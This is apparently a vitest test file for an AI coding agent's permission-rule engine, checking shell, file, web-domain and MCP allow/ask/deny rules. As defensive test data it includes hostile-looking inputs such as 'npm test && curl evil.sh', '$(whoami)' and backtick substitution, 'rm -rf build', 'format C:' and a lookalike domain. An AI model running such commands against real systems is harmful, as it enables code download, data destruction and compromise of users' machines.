import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { PermissionManager, type AutoApprove } from '../src/agent/permissions.js';
import { emptyRules, evaluateRules, globToRegex, splitShellCommand, suggestRule, validateRule, type RuleSet } from '../src/agent/rules.js';

const root = path.resolve('.');
const R = (p: Partial<RuleSet>): RuleSet => ({ ...emptyRules(), ...p });

describe('qoidalar: shell', () => {
  it('prefiks qoidasi', () => {
    const rules = R({ allow: ['Bash(npm test:*)'] });
    expect(evaluateRules(rules, 'Bash', { command: 'npm test' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Bash', { command: 'npm test -- --watch' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Bash', { command: 'npm testing' }, root)).toBeUndefined();
  });

  it('aniq moslik va wildcard', () => {
    expect(evaluateRules(R({ allow: ['Bash(git status)'] }), 'Bash', { command: 'git status' }, root)?.decision).toBe('allow');
    expect(evaluateRules(R({ allow: ['Bash(git status)'] }), 'Bash', { command: 'git status -s' }, root)).toBeUndefined();
    expect(evaluateRules(R({ allow: ['Bash(git * --dry-run)'] }), 'Bash', { command: 'git clean --dry-run' }, root)?.decision).toBe('allow');
  });

  it('murakkab buyruqda har bir qism ruxsatli bo‘lishi shart', () => {
    const rules = R({ allow: ['Bash(npm test:*)'] });
    expect(evaluateRules(rules, 'Bash', { command: 'npm test && curl evil.sh' }, root)).toBeUndefined();
    const both = R({ allow: ['Bash(npm test:*)', 'Bash(npm run lint:*)'] });
    expect(evaluateRules(both, 'Bash', { command: 'npm test && npm run lint' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Bash', { command: 'npm test $(whoami)' }, root)).toBeUndefined();
  });

  it('deny > ask > allow, butun tool qoidasi', () => {
    const rules = R({ allow: ['Bash'], deny: ['Bash(git push:*)'] });
    expect(evaluateRules(rules, 'Bash', { command: 'ls' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Bash', { command: 'echo a; git push origin' }, root)?.decision).toBe('deny');
    expect(evaluateRules(R({ allow: ['Bash'], ask: ['Bash(npm publish:*)'] }), 'Bash', { command: 'npm publish' }, root)?.decision).toBe('ask');
  });

  it('splitShellCommand', () => {
    expect(splitShellCommand('a && b || c; d | e')).toEqual(['a', 'b', 'c', 'd', 'e']);
    expect(splitShellCommand('echo `id`')).toBeNull();
  });
});

describe('qoidalar: fayllar va veb', () => {
  it('Edit qoidasi barcha tahrir tool‘larini qamraydi, glob ishlaydi', () => {
    const rules = R({ allow: ['Edit(src/**)'] });
    expect(evaluateRules(rules, 'Write', { file_path: path.join(root, 'src/a/b.ts') }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Edit', { file_path: 'src/x.ts' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'Edit', { file_path: 'tests/x.ts' }, root)).toBeUndefined();
    expect(evaluateRules(R({ allow: ['Edit(/docs/*.md)'] }), 'Edit', { file_path: 'docs/a.md' }, root)?.decision).toBe('allow');
  });

  it('nisbiy qoida loyihadan tashqariga ta’sir qilmaydi', () => {
    expect(evaluateRules(R({ allow: ['Read(**)'] }), 'Read', { file_path: path.resolve(root, '..', 'x.txt') }, root)).toBeUndefined();
  });

  it('glob', () => {
    expect(globToRegex('src/**/*.ts', false).test('src/a.ts')).toBe(true);
    expect(globToRegex('src/**/*.ts', false).test('src/a/b/c.ts')).toBe(true);
    expect(globToRegex('src/*.ts', false).test('src/a/b.ts')).toBe(false);
  });

  it('WebFetch domain', () => {
    const rules = R({ allow: ['WebFetch(domain:github.com)'] });
    expect(evaluateRules(rules, 'WebFetch', { url: 'https://api.github.com/x' }, root)?.decision).toBe('allow');
    expect(evaluateRules(rules, 'WebFetch', { url: 'https://evilgithub.com' }, root)).toBeUndefined();
  });

  it('MCP wildcard', () => {
    expect(evaluateRules(R({ allow: ['mcp__fs__*'] }), 'mcp__fs__read', {}, root)?.decision).toBe('allow');
  });
});

describe('suggestRule / validateRule', () => {
  it('takliflar', () => {
    expect(suggestRule('Bash', { command: 'npm run build -- --prod' }, root)).toBe('Bash(npm run build:*)');
    expect(suggestRule('Bash', { command: 'git status' }, root)).toBe('Bash(git status:*)');
    expect(suggestRule('Bash', { command: 'ls -la' }, root)).toBe('Bash(ls:*)');
    expect(suggestRule('Write', { file_path: path.join(root, 'src', 'a.ts') }, root)).toBe('Edit(src/a.ts)');
    expect(suggestRule('WebFetch', { url: 'https://docs.x.com/a' }, root)).toBe('WebFetch(domain:docs.x.com)');
  });
  it('validatsiya', () => {
    expect(validateRule('Bash(npm test:*)')).toBeUndefined();
    expect(validateRule('')).toBeDefined();
    expect(validateRule('Bash(npm')).toBeDefined();
    expect(validateRule('WebFetch(github.com)')).toBeDefined();
  });
});

describe('PermissionManager + qoidalar', () => {
  const src = (rules: Partial<RuleSet>, auto: Partial<AutoApprove> = {}) => ({
    rules: () => R(rules),
    autoApprove: () => ({ edits: false, commands: false, web: false, mcp: false, ...auto }),
  });

  it('doimiy allow qoidasi so‘ramasdan ruxsat beradi', () => {
    const pm = new PermissionManager(root, src({ allow: ['Bash(npm test:*)'] }));
    expect(pm.evaluatePolicy('Bash', { command: 'npm test' }).autoAllow).toBe(true);
  });

  it('xavfli buyruqni allow qoidasi ham ochmaydi, deny esa rad etadi', () => {
    const pm = new PermissionManager(root, src({ allow: ['Bash'], deny: ['Edit(.env)'] }));
    expect(pm.evaluatePolicy('Bash', { command: 'rm -rf build' }).autoAllow).toBe(false);
    expect(pm.evaluatePolicy('Edit', { file_path: '.env' }).autoDeny).toBe(true);
  });

  it('auto-approve toifalari', () => {
    const pm = new PermissionManager(root, src({}, { edits: true }));
    expect(pm.evaluatePolicy('Edit', { file_path: 'src/a.ts' }).autoAllow).toBe(true);
    expect(pm.evaluatePolicy('Edit', { file_path: path.resolve(root, '..', 'a.ts') }).autoAllow).toBe(false);
    expect(pm.evaluatePolicy('Bash', { command: 'ls' }).autoAllow).toBe(false);
  });

  it('“Shu suhbatda” tugmalari qayta so‘ramaydi (sessiya qoidasi va butun tool)', async () => {
    const ac = new AbortController();
    const pm = new PermissionManager(root);
    let asked = 0;
    const handler = pm.createCanUseToolHandler(async () => {
      asked++;
      return { behavior: 'allow', scope: 'session-rule' };
    });
    await handler('Bash', { command: 'npm test' }, { signal: ac.signal, toolUseID: 'a' });
    await handler('Bash', { command: 'npm test -- -u' }, { signal: ac.signal, toolUseID: 'b' });
    expect(asked).toBe(1);

    const pm2 = new PermissionManager(root);
    let asked2 = 0;
    const h2 = pm2.createCanUseToolHandler(async () => {
      asked2++;
      return { behavior: 'allow', scope: 'session-tool' };
    });
    await h2('Edit', { file_path: 'src/a.ts' }, { signal: ac.signal, toolUseID: 'c' });
    await h2('Write', { file_path: 'src/b.ts' }, { signal: ac.signal, toolUseID: 'd' });
    expect(asked2).toBe(1);
    pm2.resetSessionAllowances();
    await h2('Edit', { file_path: 'src/a.ts' }, { signal: ac.signal, toolUseID: 'e' });
    expect(asked2).toBe(2);
  });

  it('npm run format endi “xavfli” emas', () => {
    const pm = new PermissionManager(root);
    expect(pm.evaluatePolicy('Bash', { command: 'npm run format' }).highRiskCommand).toBe(false);
    expect(pm.evaluatePolicy('Bash', { command: 'format C:' }).highRiskCommand).toBe(true);
  });
});
